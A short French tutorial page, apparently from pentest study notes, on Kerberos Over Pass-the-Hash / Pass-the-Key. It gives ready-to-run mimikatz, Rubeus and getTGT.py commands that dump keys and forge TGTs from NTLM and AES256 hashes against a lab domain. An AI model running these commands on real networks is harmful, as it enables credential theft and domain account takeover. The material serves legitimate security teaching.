---
icon: key
---

# Over Pass-the-Hash / Pass-the-Key

Kerberos supporte plusieurs types de clés, notamment `RC4`, `AES128` et `AES256`.

Avec `mimikatz`, la commande suivante ouvre une nouvelle session et modifie aussi le contexte Kerberos en mémoire.

```bash
.\mimikatz.exe

sekurlsa::pth /user:administrador /domain:whoami.local /ntlm:a87f3a337d73085c45f9416be5787d86
```

<figure><img src="../../.gitbook/assets/image (3312).png" alt=""><figcaption></figcaption></figure>

Une fois ce contexte chargé, nous pouvons demander un TGT avec `Rubeus`.

```bash
.\Rubeus.exe asktgt /domain:whoami.local /user:administrador /rc4:a87f3a337d73085c45f9416be5787d86 /ptt
```

Cette commande récupère le TGT du compte et l’injecte directement en mémoire.

<figure><img src="../../.gitbook/assets/{A29AAC3A-D054-4A2F-B395-DA99718358DD}.png" alt=""><figcaption></figcaption></figure>

Pour voir les clés Kerberos présentes en mémoire pour un compte, nous pouvons utiliser `sekurlsa::ekeys`.

```bash
.\mimikatz.exe

sekurlsa::ekeys
```

Nous récupérons alors plusieurs représentations de la même clé, par exemple en `RC4` et en `AES256`.

<figure><img src="../../.gitbook/assets/{2823A2EE-D1F2-42D4-A7E4-16FA91679A6C}.png" alt=""><figcaption></figcaption></figure>

Nous pouvons ensuite demander un TGT avec la clé AES.

```bash
.\Rubeus.exe asktgt /domain:whoami.local /user:administrador /aes256:ed4d2f076e72933e67f5da9e4f4e5f21da0ba8d491a20b40b4aaa377dc81d5b5 /ptt
```

Sous Linux, la même opération peut se faire avec `getTGT.py`.

```bash
getTGT.py whoami.local/administrador -hashes :a87f3a337d73085c45f9416be5787d86 
```

<figure><img src="../../.gitbook/assets/{1157132A-AF5A-44C1-957C-0B5C7D660AE6}.png" alt=""><figcaption></figcaption></figure>
